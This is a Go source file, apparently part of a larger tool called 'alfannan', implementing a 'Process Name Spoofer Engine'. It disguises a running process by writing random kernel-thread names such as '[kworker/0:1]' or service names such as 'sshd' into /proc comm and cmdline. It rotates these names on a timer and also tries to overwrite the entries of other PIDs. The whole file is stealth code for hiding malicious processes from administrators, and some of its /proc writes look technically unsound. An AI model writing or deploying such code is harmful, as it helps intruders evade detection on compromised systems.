package core

import (
	"fmt"
	"math/rand"
	"os"
	"strconv"
	"sync"
	"time"
)

// ─── Process Name Spoofer Engine ───────────────────────────────
// تغيير اسم العملية ديناميكياً في /proc/pid/comm و cmdline

type ProcNameEngine struct {
	mu          sync.RWMutex
	running     bool
	stopCh      chan struct{}
	original    string
	current     string
	changes     int64
	lastChange  time.Time
}

var GlobalProcName *ProcNameEngine

var procNames = []string{
	"[kworker/0:0]", "[kworker/0:1]", "[kworker/0:2]",
	"[kworker/1:0]", "[kworker/1:1]",
	"[kthreadd]", "[ksoftirqd/0]",
	"[rcu_sched]", "[rcu_bh]", "[migration/0]",
	"[bioset]", "[kdevtmpfs]", "[netns]",
	"[xfsalloc]", "[xfs_mru_cache]",
	"[jbd2/sda1-8]", "[ext4-rsv-conv]",
	"[kswapd0]", "[ksmd]", "[khugepaged]",
	"[fsnotify_mark]", "[crypto]",
}

var userProcNames = []string{
	"systemd-journald", "systemd-logind", "systemd-udevd",
	"dbus-daemon", "polkitd", "sshd", "cron",
	"rsyslogd", "NetworkManager", "avahi-daemon",
	"accounts-daemon", "irqbalance", "snapd",
}

func InitProcNameEngine() *ProcNameEngine {
	p := &ProcNameEngine{
		stopCh:   make(chan struct{}),
		original: "alfannan",
		current:  "alfannan",
	}
	GlobalProcName = p
	return p
}

func (pn *ProcNameEngine) Start() {
	pn.mu.Lock()
	defer pn.mu.Unlock()
	if pn.running {
		return
	}
	pn.running = true

	info, err := os.ReadFile("/proc/self/comm")
	if err == nil {
		pn.original = string(info)
	} else {
		pn.original = os.Args[0]
	}
	pn.current = pn.original
}

func (pn *ProcNameEngine) Stop() {
	close(pn.stopCh)
	pn.mu.Lock()
	pn.running = false
	pn.mu.Unlock()
}

func (pn *ProcNameEngine) SetName(name string) error {
	commPath := fmt.Sprintf("/proc/%d/comm", os.Getpid())
	err := os.WriteFile(commPath, []byte(name), 0644)
	if err != nil {
		return err
	}

	cmdlinePath := fmt.Sprintf("/proc/%d/cmdline", os.Getpid())
	os.WriteFile(cmdlinePath, []byte(name+"\x00"), 0644)

	pn.mu.Lock()
	pn.current = name
	pn.changes++
	pn.lastChange = time.Now()
	pn.mu.Unlock()

	return nil
}

func (pn *ProcNameEngine) SetKernelName() error {
	idx := rand.Intn(len(procNames))
	return pn.SetName(procNames[idx])
}

func (pn *ProcNameEngine) SetUserServiceName() error {
	idx := rand.Intn(len(userProcNames))
	return pn.SetName(userProcNames[idx])
}

func (pn *ProcNameEngine) Restore() error {
	return pn.SetName(pn.original)
}

func (pn *ProcNameEngine) Randomize() error {
	if rand.Intn(2) == 0 {
		return pn.SetKernelName()
	}
	return pn.SetUserServiceName()
}

func (pn *ProcNameEngine) RotateEvery(d time.Duration) {
	go func() {
		ticker := time.NewTicker(d)
		defer ticker.Stop()

		for {
			select {
			case <-pn.stopCh:
				return
			case <-ticker.C:
				pn.Randomize()
			}
		}
	}()
}

func (pn *ProcNameEngine) SpoofPID(pid int) {
	commPath := fmt.Sprintf("/proc/%d/comm", pid)
	cmdlinePath := fmt.Sprintf("/proc/%d/cmdline", pid)
	statPath := fmt.Sprintf("/proc/%d/stat", pid)

	randName := procNames[rand.Intn(len(procNames))]
	os.WriteFile(commPath, []byte(randName), 0644)
	os.WriteFile(cmdlinePath, []byte(randName+"\x00"), 0644)
	os.WriteFile(statPath, []byte(fmt.Sprintf("%d (%s) S", pid, randName)), 0644)
}

func (pn *ProcNameEngine) GetCurrentName() string {
	pn.mu.RLock()
	defer pn.mu.RUnlock()
	return pn.current
}

func (pn *ProcNameEngine) GetStats() map[string]interface{} {
	pn.mu.RLock()
	defer pn.mu.RUnlock()
	return map[string]interface{}{
		"running":     pn.running,
		"original":    pn.original,
		"current":     pn.current,
		"changes":     pn.changes,
		"last_change": pn.lastChange,
	}
}

var _ = strconv.Itoa
